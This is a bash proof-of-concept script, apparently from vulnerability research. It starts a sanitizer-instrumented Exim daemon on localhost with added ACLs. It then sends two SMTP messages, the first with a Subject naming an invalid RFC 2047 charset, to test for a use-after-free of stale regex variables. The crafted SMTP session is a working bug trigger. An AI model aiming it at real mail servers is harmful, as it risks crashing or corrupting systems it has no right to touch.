#!/bin/bash
# ---------------------------------------------------------------------------
# State-pollution verification: attempt to close the last gap -- a STOCK Exim daemon driven
# over SMTP into the cross-message UAF.
#
# Established by verify_exim_e07_data_trigger.sh:
#   default headers_charset = "ISO-8859-1"; a syntactically PERFECT expansion
#   ${if match{abcdef}{(a)(b)}{${rfc2047d:<data>}}{N}} fails when <data> is
#   an RFC 2047 word naming an unsupported charset, and leaves $1/$2/$0
#   behind in a stock `exim -be` process.
#
# This script asks whether a real daemon then frees that store at a message
# boundary and later dereferences the stale global.  It uses ONLY local
# sockets on 127.0.0.1 against a locally built binary.
#
# Config additions (all syntactically valid, documented Exim constructs):
#   acl_smtp_mail = acl_check_mail
#   acl_check_mail:  warn set acl_m_probe = $1       <- reads stale numeric var
#   acl_check_data:  warn set acl_m_trigger = ${if match{...}{...}{${rfc2047d:$h_subject:}}{N}}
#
# Session: message 1 carries the hostile Subject -> failed expansion;
# RSET / message 2 crosses store_reset() and acl_check_mail expands $1.
# ---------------------------------------------------------------------------
set -u
W=/tmp/exim_e07_daemon
EX=WORK/exim-builds/exim-asan
SRC=WORK/exim_proxy_poc/configure
PORT=2531
ASAN_PREFIX=$W/asan

rm -rf "$W"
mkdir -p "$W/logs" "$W/spool"
chmod 777 "$W" "$W/logs" "$W/spool"

echo "=== [1/5] derive config ==="
python3 - "$SRC" "$W/configure" "$W" <<'PY'
import sys
src, out, W = sys.argv[1], sys.argv[2], sys.argv[3]
t = open(src, errors="replace").read()
t = t.replace("spool_directory = WORK/exim_proxy_poc/spool",
              "spool_directory = " + W + "/spool")
t = t.replace("log_file_path = WORK/exim_proxy_poc/logs/%slog",
              "log_file_path = " + W + "/logs/%slog")
t = t.replace("acl_smtp_rcpt =         acl_check_rcpt",
              "acl_smtp_mail =         acl_check_mail\n"
              "acl_smtp_rcpt =         acl_check_rcpt", 1)
t = t.replace("begin acl\n",
              "begin acl\n\n"
              "acl_check_mail:\n"
              "  warn    set acl_m_probe = $1\n"
              "  accept\n", 1)
t = t.replace("acl_check_rcpt:\n", "acl_check_rcpt:\n\n  accept\n", 1)
t = t.replace("acl_check_data:\n",
              "acl_check_data:\n\n"
              "  warn    set acl_m_trigger = "
              "${if match{abcdef}{(a)(b)}{${rfc2047d:$h_subject:}}{N}}\n", 1)
open(out, "w").write(t)
PY
chmod 644 "$W/configure"
grep -n "acl_smtp_mail\|acl_check_mail:\|acl_m_probe\|acl_m_trigger\|spool_directory\|log_file_path" "$W/configure" | head -12

export ASAN_OPTIONS=detect_leaks=0:abort_on_error=0:symbolize=1:allocator_may_return_null=1:log_path=$ASAN_PREFIX
export UBSAN_OPTIONS=halt_on_error=0:print_stacktrace=0

echo "=== [2/5] config syntax check ==="
"$EX" -C "$W/configure" -bV > "$W/bV.log" 2>&1
echo "BV_RC=$?"
tail -n 8 "$W/bV.log"

echo "=== [3/5] start daemon on 127.0.0.1:$PORT ==="
"$EX" -C "$W/configure" -bdf -oX "$PORT" > "$W/daemon.log" 2>&1
echo "DAEMON_LAUNCH_RC=$?"
for i in $(seq 1 60); do
  if python3 -c "import socket,sys; s=socket.socket(); s.settimeout(1); sys.exit(0 if s.connect_ex(('127.0.0.1',$PORT))==0 else 1)" 2>/dev/null; then
    echo "PORT_READY after ${i}s"; break
  fi
  sleep 1
done

echo "=== [4/5] SMTP conversation (two messages + RSET) ==="
python3 - "$PORT" "$W/smtp.log" <<'PY'
import socket, sys, time
port = int(sys.argv[1]); log = open(sys.argv[2], "w")
def rec(tag, v):
    log.write(tag + ": " + repr(v) + "\n"); log.flush()
try:
    s = socket.create_connection(("127.0.0.1", port), 10)
    s.settimeout(8)
    f = s.makefile("rb")
    def response():
        out = []
        while True:
            line = f.readline()
            if not line: break
            t = line.decode(errors="replace").rstrip("\r\n")
            out.append(t)
            if len(t) >= 4 and t[3] == " ": break
        return out
    def cmd(c):
        s.sendall((c + "\r\n").encode())
        r = response(); rec("C " + c, r); return r
    rec("GREET", response())
    cmd("EHLO localhost")
    cmd("MAIL FROM:<a@example.com>")
    cmd("RCPT TO:<b@example.com>")
    cmd("DATA")
    s.sendall(b"Subject: =?ZZZINVALID?Q?abc?=\r\n"
              b"From: <a@example.com>\r\n"
              b"To: <b@example.com>\r\n"
              b"\r\nbody\r\n.\r\n")
    rec("MSG1_DATA", response())

    # RSET calls smtp_reset() -> store_reset(); then MAIL FROM runs
    # acl_check_mail which expands $1, the stale numeric variable.
    cmd("RSET")
    cmd("MAIL FROM:<c@example.com>")
    cmd("RCPT TO:<d@example.com>")
    cmd("DATA")
    s.sendall(b"Subject: plain\r\nFrom: <c@example.com>\r\n"
              b"To: <d@example.com>\r\n\r\nbody2\r\n.\r\n")
    rec("MSG2_DATA", response())
    cmd("QUIT")
    s.close()
    rec("RESULT", "SESSION_COMPLETE")
except Exception as e:
    rec("RESULT", "EXCEPTION " + repr(e))
log.close()
PY
cat "$W/smtp.log"

echo "=== [5/5] sanitizer evidence ==="
sleep 2
echo "--- asan reports ---"
ls -1 "$W"/asan.* 2>/dev/null | wc -l
for f in "$W"/asan.*; do
  [ -f "$f" ] || continue
  echo "--- $(basename "$f") ---"
  grep -m1 "ERROR: AddressSanitizer" "$f"
  grep -m1 "SUMMARY: AddressSanitizer" "$f"
  grep -E "^    #0 |^    #1 |^    #2 " "$f" | head -4
done
echo "--- daemon log tail ---"
tail -n 25 "$W/daemon.log" 2>/dev/null
echo "--- main log tail ---"
tail -n 25 "$W/logs/mainlog" 2>/dev/null

echo "=== cleanup ==="
# Only kill the daemon bound to our private port; never pkill -f (would match
# this SSH command line itself).
pids=$(ps -eo pid,args | awk -v p="$PORT" '/[e]xim-asan/ && $0 ~ ("-oX " p) {print $1}')
for p in $pids; do kill -9 "$p" 2>/dev/null && echo "killed $p"; done
echo DONE "$W"
